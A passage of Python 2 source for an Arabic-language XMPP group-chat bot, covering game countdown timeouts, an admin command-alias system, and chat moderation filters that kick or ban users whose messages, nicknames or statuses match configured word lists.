  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==11 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==11 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==11 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==11 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[9])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]  
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty11(g,n,u,p):
 try:	
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==12 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==12 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==12 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==12 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==12 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==12:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[10])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))    
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty12(g,n,u,p):
 try:	
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==13 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==13 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==13 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==13 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==13 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==13 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[11])    
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))   
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty13(g,n,u,p):
 try:	
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==14 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==14 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==14 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==14 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==14 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==14 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[12])    
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))  
   del START1[n]  
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty14(g,n,u,p):
 try:	
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==15 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==15 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==15 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==15 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==15 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==15 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[13])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))  
   del START1[n]   
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass   
   
def natoxty15(g,n,u,p):
 try:	
  time.sleep(Game_Time_out)
  if Melody_Game['melody'][n][u]['a']==16 and n in START1: 
   msg(g,n, "5")  
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==16 and n in START1: 
   msg(g,n, "4")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==16 and n in START1: 
   msg(g,n, "3")
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==16 and n in START1: 
   msg(g,n, "2")
  time.sleep(1) 
  if Melody_Game['melody'][n][u]['a']==16 and n in START1: 
   msg(g,n, "1") 
  time.sleep(1)  
  if Melody_Game['melody'][n][u]['a']==16 and n in START1:
   del Melody_Game['melody'][n][u]
   write_file(Melody_Game_FILE, str(Melody_Game))	 
   msg(g,n, Game_Time_out_R[14])  
   del Game_Bot1[n][u]  
   write_file(Game_Bot1_FILE, str(Game_Bot1))  
   del START1[n] 
   msg(g,n, "تم اغلاق ملف اللعبة")      
 except: pass
 
AUto_stop_game = AUTO_STOP_GAME

def stop_game_auto1(g,n,u,p):
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==1 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto2(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==2 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto3(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==3 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto4(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==4 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto5(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==5 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto6(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==6 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto7(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==7 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto8(g,n,u,p):
 try:	
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==8 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass	
	
def stop_game_auto9(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==9 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass	
	
def stop_game_auto10(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==10 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto11(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==11 and n in START1:
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto12(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==12 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass
	
def stop_game_auto13(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==13 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass	
	
def stop_game_auto14(g,n,u,p):	
 try:
  time.sleep(AUTO_STOP_GAME_TIME)
  if Melody_Game['melody'][n][u]['c']==14 and n in START1: 
   del START1[n] 
   msg(g,n, AUto_stop_game) 
 except: pass	
	

######################################################
######################################################
# امر الاختصارات

def hnd_melody_alias(t, s, p):
 if not s[1] in GROUPCHATS:
  return
 Wacc=access_level=str(user_level(s[1]+'/'+s[2], s[1]))  
 if not s[1] in MUC_Alias:
        MUC_Alias[s[1]]={} 
 if not p: 
  reply(t, s, s[2]+' : '+XAlias[19]) 		 	 
 else:  
  sx=p.split()
  if sx[0]==XAlias[7]: #show_global
   if Wacc == "100":      
     rep=''
     for x in GMUC_Alias:
      rep+=x+"="
      for c in GMUC_Alias[x].keys():
       rep+=c+"\n"
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XAlias[16]) 
     return	 
   else: reply(t, s, s[2]+' : '+XAlias[20])	  	 
	 
  elif sx[0]==XAlias[3]: #show
     rep=''
     for x in MUC_Alias[s[1]].keys():
      rep+=x+"="
      for c in MUC_Alias[s[1]][x].keys():
       rep+=c+"\n"
     if len(rep):		
      reply(t, s, s[2]+' : '+"\n"+rep)
     else: reply(t, s, s[2]+' : '+XAlias[16]) 
     return	 
	 
	 
  elif sx[0]==XAlias[6]: #del_global
   if Wacc == "100":    
    sr=p.split()
    if p.count('='): alias=p.split("حذف-عام ".decode('utf8'))[1].split("=")[0]   
    else: alias=sr[1]   
    if alias in GMUC_Alias: 
     del GMUC_Alias[alias]	          
     write_file(GMUC_Alias_FILE, str(GMUC_Alias))
     reply(t, s, s[2]+' : '+XAlias[14])   
    else: reply(t, s, s[2]+' : '+XAlias[15]) 	  
    return	
   else: reply(t, s, s[2]+' : '+XAlias[20])	   
   
  elif sx[0]==XAlias[2]: #del
   sr=p.split()
   if p.count('='): alias=p.split("حذف ".decode('utf8'))[1].split("=")[0]   
   else: alias=sr[1]   
   if alias in MUC_Alias[s[1]].keys(): 
      del MUC_Alias[s[1]][alias]	          
      write_file(MUC_Alias_FILE, str(MUC_Alias))
      reply(t, s, s[2]+' : '+XAlias[14])   
   else: reply(t, s, s[2]+' : '+XAlias[15]) 	  
   return	

  elif sx[0]==XAlias[8]: #clear_global
   if Wacc == "100":  	
      write_file(GMUC_Alias_FILE, str('{}'))
      reply(t, s, s[2]+' : '+XAlias[18])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
   else: reply(t, s, s[2]+' : '+XAlias[20])	
  elif sx[0]==XAlias[4]: #clear	
   del MUC_Alias[s[1]]
   write_file(MUC_Alias_FILE, str(MUC_Alias))
   reply(t, s, s[2]+' : '+XAlias[17])
   return   

   
  elif sx[0]==XAlias[5]:   #add_global
   if Wacc == "100":   
    if not p.count('='): reply(t, s, s[2]+' : '+XAlias[9])
    else:  
     alias=p.split("اضافة-عامة ".decode('utf8'))[1].split("=")[0] 
     commandsx=p.split("=")[1].split()[0]  
     new_commands=p.split("=")[1]     
     if commandsx in COMMAND1S:
      acc=COMMAND1S[commandsx]['access']
      if Wacc == "100":
       if not alias in GMUC_Alias:	 
        GMUC_Alias[alias]={}      
        GMUC_Alias[alias][new_commands]={}    
        write_file(GMUC_Alias_FILE, str(GMUC_Alias))
        reply(t, s, s[2]+' : '+XAlias[10])
       else:	
        del GMUC_Alias[alias]	 
        GMUC_Alias[alias]={}      
        GMUC_Alias[alias][new_commands]={}    
        write_file(GMUC_Alias_FILE, str(GMUC_Alias))
        reply(t, s, s[2]+' : '+XAlias[11])	  
      else: reply(t, s, s[2]+' : '+XAlias[12])   
     else: reply(t, s, s[2]+' : '+XAlias[13])
   else: reply(t, s, s[2]+' : '+XAlias[20]) 
	
  elif sx[0]==XAlias[1]:   
   if not p.count('='): reply(t, source, source[2]+' : '+XAlias[9])#add
   else:  
    alias=p.split("اضافة ".decode('utf8'))[1].split("=")[0] 
    commandsx=p.split("=")[1].split()[0]  
    new_commands=p.split("=")[1]   
    if commandsx in COMMAND1S:
     acc=COMMAND1S[commandsx]['access']
     if Wacc == "100":
      if not alias in MUC_Alias[s[1]].keys():	 
       MUC_Alias[s[1]][alias]={}      
       MUC_Alias[s[1]][alias][new_commands]={}    
       write_file(MUC_Alias_FILE, str(MUC_Alias))
       reply(t, s, s[2]+' : '+XAlias[10])
      else:	
       del MUC_Alias[s[1]][alias]	 
       MUC_Alias[s[1]][alias]={}      
       MUC_Alias[s[1]][alias][new_commands]={}    
       write_file(MUC_Alias_FILE, str(MUC_Alias))
       reply(t, s, s[2]+' : '+XAlias[11])	  
     else: reply(t, s, s[2]+' : '+XAlias[12])   
    else: reply(t, s, s[2]+' : '+XAlias[13])   

	
  else: reply(t, s, s[2]+' : '+XAlias[19]) 		
register(hnd_melody_alias, XAlias[0], 30)	



def hnd_alias(r, t, s, p):     
    if not p: return
    if s[2]==get_bot_nick(s[1]): return	   
    if not s[1] in MUC_Alias:
        MUC_Alias[s[1]]={} 
    sp=p.split()			
    room = [s[1]+'/'+s[2], s[1], s[2], s[3]]	
    try: 	
     if sp[0] in MUC_Alias[s[1]].keys():  	
      MSG="".join(MUC_Alias[s[1]][sp[0]].keys())	
      commands=MSG.split(' ')[0]		 
      s5=MSG.split(commands)[1]	
      try: s8=MSG.split(' ')[1]	
      except: s8="" 		 
      if "%*" not in s5: 
         call_command_2handlere(commands, t, room,s8) 	 
      else:	 
       if "%*" in s5 and " " in p:	 
        if "%*" in s5 and commands =="acl":
         if "*" in s5:	 
            s6=s5.replace("%*",sp[1])			
            call_command_2handlere(commands, t, room,s6)			
         else: 
          s6=s5.replace("%*",sp[1]+" *") 
          call_command_2handlere(commands, t, room,s6)		 
        elif "%*" in s5 :
            s6=s5.replace("%*",sp[1])				
            call_command_2handlere(commands, t, room,s6)			
       else: 
        msg(s[3],s[1],XAlias[21])
     else: pass
    except: pass		
	
    try: 	
     if sp[0] in GMUC_Alias: 	
      MSG1="".join(GMUC_Alias[sp[0]].keys())	
      commands=MSG1.split(' ')[0]		 
      g5=MSG1.split(commands)[1]	
      try: g8=MSG1.split(' ')[1]	
      except: g8="" 		 
      if "%*" not in g5: 
         call_command_2handlere(commands, t, room,g8) 	 
      else:	 
       if "%*" in g5 and " " in p:	 
        if "%*" in g5 and commands =="acl":
         if "*" in g5:	 
            g6=g5.replace("%*",sp[1])			
            call_command_2handlere(commands, t, room,g6)			
         else: 
          g6=g5.replace("%*",sp[1]+" *")	 
          call_command_2handlere(commands, t, room,g6)		 
        elif "%*" in g5 :
            g6=g5.replace("%*",sp[1])			
            call_command_2handlere(commands, t, room,g6)			
       else: 
        msg(s[3],s[1],XAlias[21])
     else: pass
    except: pass	 
register_message_handler(hnd_alias)

######################################################
######################################################
#ارتباطات فلترة
def nawrsx1(body,groupchat):
        global smart
        if not groupchat in smart or not smart[groupchat].keys():
                return
        for i in Smail:
         if i in body:
          body=body.replace(i,"") 		
        for y in rmoz:
         if y in body:
          body=body.replace(y,"")  	
        body=body.lower()  		
        for x in smart[groupchat].keys():
                if x in body:
                        return True
        return False
def nawrs1(body,chat):
        global Gsmart
        for i in Smail:
         if i in body:
          body=body.replace(i,"") 		
        for y in rmoz:
         if y in body:
          body=body.replace(y,"")  	
        body=body.lower() 
        for x in Gsmart:
                if x in body:
                        return True
        return False

def nawrsx2(body,groupchat):
        global BADall
        if not groupchat in BADall or not BADall[groupchat].keys():
                return
        for i in Smail:
         if i in body:
          body=body.replace(i,"") 		
        for y in rmoz:
         if y in body:
          body=body.replace(y,"")  	
        body=body.lower() 
        for x in BADall[groupchat].keys():
                if x in body:
                        return True
        return False
def nawrs2(body,chat):
        global GBADall
        for i in Smail:
         if i in body:
          body=body.replace(i,"") 		
        for y in rmoz:
         if y in body:
          body=body.replace(y,"")  	
        body=body.lower()    
        for x in GBADall:
                if x in body:
                        return True
        return False	
def hnd_filter_msg11(r, t, s, p):
    global msgx        
    if not p: return
    if s[2]==get_bot_nick(s[1]): return
    if not s[1] in msgx:
        msgx[s[1]]={}        
    jid = get_true_jid(s)
    if p in msgx[s[1]].keys():
        msg(s[3],s[1],"".join(msgx[s[1]][p]["قول".decode('utf8')].keys()))    
    if p in Gmsgx:
        msg(s[3],s[1],"".join(Gmsgx[p]["قول".decode('utf8')].keys()))    		
register_message_handler(hnd_filter_msg11)

def hnd_filter_msg1(r, t, s, p):
    global smart
    global BADall    
    if not p: return
    if s[2]==get_bot_nick(s[1]): return
    if not s[1] in smart:
        smart[s[1]]={}
    if not s[1] in BADall:
        BADall[s[1]]={}        
    jid = get_true_jid(s)  
    s2 = [s[1]+'/'+s[2], s[1], s[2], s[3]]
    if t in "chat":	
     if len(p) >BAD_MSG_BOT:
      if "طرد".decode('utf8') in Tolls_BOT:
       filter_melody1 (s, natox7x7, 'role', 'none') 	 
      elif "فصل".decode('utf8') in Tolls_BOT:
       filter_melody1 (s, natox7x7, 'affiliation', 'outcast') 	 
      else: pass   	
    if nawrsx1(p, s[1]):
        for i in Smail:
         if i in p:
          p=p.replace(i,"") 		
        for y in rmoz:
         if y in p:
          p=p.replace(y,"")  	
        p=p.lower()   
        for x in smart[s[1]].keys():
                  if x in p:                        
                        if "طرد".decode('utf8') in smart[s[1]][x].keys() :
                                filter_melody1 (s, "".join(smart[s[1]][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        else: pass        
                        if "فصل".decode('utf8') in smart[s[1]][x].keys() :
                                filter_melody1 (s, "".join(smart[s[1]][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass 	 
						
    if nawrs1(p, s[1]):
        for i in Smail:
         if i in p:
          p=p.replace(i,"") 		
        for y in rmoz:
         if y in p:
          p=p.replace(y,"")  	
        p=p.lower()                              
        for x in Gsmart:
                if x in p:
                        if "طرد".decode('utf8') in Gsmart[x].keys() :
                                filter_melody1 (s, "".join(Gsmart[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        else: pass        
                        if "فصل".decode('utf8') in Gsmart[x].keys() :
                                filter_melody1 (s, "".join(Gsmart[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass    

##
    if nawrsx2(p, s[1]):
        for i in Smail:
         if i in p:
          p=p.replace(i,"") 		
        for y in rmoz:
         if y in p:
          p=p.replace(y,"")  	
        p=p.lower()    
        for x in BADall[s[1]].keys():
                  if x in p:                        
                        if "طرد".decode('utf8') in BADall[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADall[s[1]][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        else: pass        
                        if "فصل".decode('utf8') in BADall[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADall[s[1]][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass 	 
						
    if nawrs2(p, s[1]):
        for i in Smail:
         if i in p:
          p=p.replace(i,"") 		
        for y in rmoz:
         if y in p:
          p=p.replace(y,"")  	
        p=p.lower()           
        for x in GBADall:
                if x in p:
                        if "طرد".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        else: pass        
                        if "فصل".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass    
##
 
register_message_handler(hnd_filter_msg1)


######################################################
######################################################
# -*- coding: utf-8 -*-
MCF_NS = 'http://jabber.ru/muc-filter'
Filter2 = True
Filter3 = True
Filter4 = True
Filter6 = True

MUC_FILT = {'fastjoin':{},'pvlock':{}}

import random	
zrange = range(35000, 40000)
def badchina(china):
        for char in china:
                try:
                        num = ord(char)
                        if num in zrange:
                                return True
                except:
                        continue
        return False
#ok
def checkres(data):
 for x in RES_BAD:
  if x in data:
   return True
 return False
def Nick_Sp2(nick):
        nick=nick.lower()
        nick=u' '+nick+u' '
        for x in NICK_BAD:
                if nick.count(x):
                        return True
        return False
def Nick_Sp1(resource):
        resource=resource.lower()
        resource=u' '+resource+u' '
        for x in RES_BAD:
                if resource.count(x):
                        return True
        return False

def order_words(body):
        body=body.lower()
        body=u' '+body+u' '
        for x in MSG_BAD2:
                if body.count(x):
                        return True
        return False

def order_56ords(body):
        body=body.lower()
        body=u' '+body+u' '
        for x in ADB:
                if body.count(x):
                        return True
        return False
def Status_Sp2(status):
        status=status.lower()
        status=u' '+status+u' '
        for x in Status_BAD:
                if status.count(x):
                        return True
        return False
def Status_room(status):
        status=status.lower()
        status=u' '+status+u' '
        for x in ADB:
                if status.count(x):
                        return True
        return False
def Nick_room(nick):
        nick=nick.lower()
        nick=u' '+nick+u' '
        for x in ADB:
                if nick.count(x):
                        return True
        return False
def hackbot1(body1, body2):
        try:
                if body1.split(":"):
                        data1 = body1.split(":")[1]
                if body2.split(":"):
                        data2 = body2.split(":")[1]
                if data1 == data2:
                        return True
                return False
        except: pass
def hackbot11(body1, body2):
        try:
                if body1.split(":"):
                        data1 = body1.split(":")[1]
                if body2.split(":"):
                        data2 = body2.split(":")[1]
                if data1 != data2:
                        return True
                return False
        except: pass
def checkjid1(data, groupchat):
        file='rooms-data/'+groupchat+'/users.py'
        if check_file(groupchat,'users.py'):
                try:
                        Users5 = eval(read_file(file))
                except: pass                
        if not groupchat in Black1 or not "on" in Black1[groupchat].keys():
                return		
        for x in Users5:
                if x in data:
                        return False
        return True	

def SameChar(data):
 if [x for x in data if unicodedata.category(x)=='Lo']:		
  try:
   if data not in AllowMsg:          
    if data[0]==data[1] or data[1]==data[2]or data[2]==data[3]or data[3]==data[4]or data[4]==data[5]or data[5]==data[6]or data[6]==data[7]or data[7]==data[8]or data[8]==data[9]or data[9]==data[10]or data[10]==data[11]or data[11]==data[12]or data[12]==data[13]or data[13]==data[14]or data[14]==data[15]or data[15]==data[16]or data[16]==data[17]or data[17]==data[18]or data[18]==data[19]or data[19]==data[20]or data[20]==data[21]or data[21]==data[22]or data[22]==data[23]or data[23]==data[24]or data[24]==data[25]or data[25]==data[26]or data[26]==data[27]or data[27]==data[28]or data[28]==data[29]or data[29]==data[30]or data[30]==data[31]or data[31]==data[32]or data[32]==data[33]or data[33]==data[34]or data[34]==data[35]:        
     return True				
    else: pass
  except: return False

def SmartCensor5(data):
 global CENSORX
 for i in Smail:
   if i in data:
    data=data.replace(i,"") 		
 for y in rmoz:
  if y in data:
   data=data.replace(y,"") 		
 data=data.lower()                         
 data=u' '+data+u' '
 for x in CENSORX:
  if x in data:
   return True
 return False
def capslist(data):
        for x in DABCAPS:
                if data.count(x):
                        return True
        return False	

nobadverx = ['http://syriatalk.info/caps',
             'http://syriatalk.biz/caps',
             'http://melodytalk.org/caps',	
             'http://zngar.com/caps',				 
             'http://syriatalk.org/caps',
             'http://syriatalk.us/caps',
             'http://matrixteam.org/caps',
             'http://jsmart.web.id/caps',
             'http://emoje.org/caps',
             'http://syriamoon.org/caps',
             'http://starstalk.net/caps',
             'http://sawim.ru/caps']

def checkall(data, groupchat):
 global BADall
 if not groupchat in BADall or not BADall[groupchat].keys():
  return
 for i in Smail:
   if i in data:
    data=data.replace(i,"") 		
 for y in rmoz:
  if y in data:
   data=data.replace(y,"") 		
 data=data.lower()
 for x in BADall[groupchat].keys():
  if x in data:
   if "حجب".decode('utf8') in BADall[groupchat][x].keys() :
    return True
 return False
def Gcheckall(data):
 global GBADall
 for i in Smail:
   if i in data:
    data=data.replace(i,"") 		
 for y in rmoz:
  if y in data:
   data=data.replace(y,"") 		
 data=data.lower()
 for x in GBADall:
  if x in data:
   if "حجب".decode('utf8') in GBADall[x].keys() :
    return True
 return False
def nawrs(body):
 global Gsmart
 for i in Smail:
   if i in body:
    body=body.replace(i,"") 		
 for y in rmoz:
  if y in body:
   body=body.replace(y,"") 
 body=body.lower()
 for x in Gsmart:
  if x in body:
   if "حجب".decode('utf8') in Gsmart[x].keys() :
    return True
 return False
def nawrsx(body,groupchat):
 global smart
 if not groupchat in smart or not smart[groupchat].keys():
  return 
 for i in Smail:
   if i in body:
    body=body.replace(i,"") 		
 for y in rmoz:
  if y in body:
   body=body.replace(y,"")  
 body=body.lower() 
 for x in smart[groupchat].keys():
  if x in body:
   if "حجب".decode('utf8') in smart[groupchat][x].keys() :
    return True
 return False
def Nick_nawrsx(nick):
 global GBADNICK   
 for y in rmoz:
  if y in nick:
   nick=nick.replace(y,"")  
 nick=nick.lower()
 for x in GBADNICK:
  if x in nick:
   if "حجب".decode('utf8') in GBADNICK[x].keys() :
    return True
 return False
def Nick_nawrs(nick,groupchat):
 global BADNICK
 if not groupchat in BADNICK or not BADNICK[groupchat].keys():
  return        
 for y in rmoz:
  if y in nick:
   nick=nick.replace(y,"")  
 nick=nick.lower() 
 for x in BADNICK[groupchat].keys():
  if x in nick:
   if "حجب".decode('utf8') in BADNICK[groupchat][x].keys() :
    return True
 return False
def status_nawrs(status,groupchat):
        global BANST
        if not groupchat in BANST or not BANST[groupchat].keys():
                return        
        for x in BANST[groupchat].keys():
                if x in status:
                        if "حجب".decode('utf8') in BANST[groupchat][x].keys() :
                             return True
        return False
def status_nawrsx(status):       
        for x in GBANST:
                if x in status:
                        if "حجب".decode('utf8') in GBANST[x].keys() :
                             return True
        return False
		

def MUC_ARABIC(body,chat):
 for z in GROUPCHATS[chat].keys():
  if z in body:
   if z+":" in body:
    body=body.replace(z+":","") 
   elif z+"," in body:
    body=body.replace(z+",","") 
   elif z in body:
    body=body.replace(z,"")	
 for i in Smail:
  if i in body:
   body=body.replace(i,"") 
 p=body.lower()
 for x in p:
  if x not in Arabic and x not in English: 	 
   return True
 return False
 
FILTER_USER = {}
MUC_FILT3 = {}
MUC_FILT4 = {'rd':{},'msg':{},'allow':{}}
MUC_PV = {}
MUC_PV2 = {'rd':{},'msg':{},'allow':{}}
 
######################################################
######################################################
def msgx2x(m, text,type):
    body = None
    for x in m.elements():
        if x.name == 'body':
            try: body = x.__str__()
            except: pass
    if type == "chat":
     mfrom = m['to']
    elif type == "groupchat":
     mfrom = "%s/%s" %(m['to'].split('/',1)[0],XYouRName[0])

    ms = domish.Element(('jabber:client','message'))
    ms['to'] = m['from']
    ms['from'] = mfrom
    ms['type'] = type
    ms.addElement("body", "jabber:client", text.decode('utf8'))
    return ms
	
def xs_001(m, msg):
        i = domish.Element(('jabber:client', 'presence'))
        i['type'] = 'error'
        i['to']= m['from']
        i['from']=m['to']
        i['xml:lang'] = 'en'
        i.addElement('x', 'http://jabber.org/protocol/muc')
        err = i.addElement('error')
        err['code']= XFiltMSG[66]
        err['type']='auth'
        err.addElement('forbidden','urn:ietf:params:xml:ns:xmpp-stanzas')
        err.addElement('text','urn:ietf:params:xml:ns:xmpp-stanzas').addContent(msg.decode('utf8'))
        return i
		
def xs_003(m,vv1):
        i = domish.Element(('jabber:client', 'presence'))  	
        gg= vv1			
        vv = '%s/%s'%(m['to'].split('/',1)[0],gg)	
        i['to']= vv
        i['from']=m['from']	
        return i  
		
def xs_002(m,text):
        status = ' '     
        i = domish.Element(('jabber:client', 'presence'))
        #i['type'] = i['type']
        i['to']= m['to']
        i['from']=m['from']
        #i.addElement('x', 'http://jabber.org/protocol/muc')
        i.addElement('status', 'jabber:client', text)
        i.addElement('show', 'jabber:client', 'dnd')
        return i
		

FAST_filter_speedx = {}
FAST_filter_speed1 = {}	
FAST_filter_speed2 = {}	
FAST_filter_speed3 = {}	
FAST_filter_speed4 = {}	
	
def filter_xs_003_start(m, text,type,query,iq,chat,jid,xs,cljid):
	
 if not jid in FAST_filter_speed3:
  FAST_filter_speed3[jid]={'time':0,'len':0} 
 if FAST_filter_speed3[jid]['len']>=3: 
  ban1(cljid, chat, " زيادة في تخطي الفلاتر ", jid)    
  FAST_filter_speed3[jid]['time']=time.time() 
  FAST_filter_speed3[jid]['len']=0  
 elif time.time()- FAST_filter_speed3[jid]['time']<=10:
  FAST_filter_speed3[jid]['len']+=1  
  return
 else: 
  i = xs_003(m, text)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speed3[jid]['time']=time.time() 
  FAST_filter_speed3[jid]['len']=0    	
  return
 
	
def filter_xs_002_start(m, text,type,query,iq,chat,jid,xs,cljid):

 if not jid in FAST_filter_speed4:
  FAST_filter_speed4[jid]={'time':0,'len':0} 
 if FAST_filter_speed4[jid]['len']>=3: 
  ban1(cljid, chat, " زيادة في تخطي الفلاتر ", jid)    
  FAST_filter_speed4[jid]['time']=time.time() 
  FAST_filter_speed4[jid]['len']=0  
 elif time.time()- FAST_filter_speed4[jid]['time']<=10:
  FAST_filter_speed4[jid]['len']+=1  
  return
 else: 
  i = xs_002(m, text)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speed4[jid]['time']=time.time() 
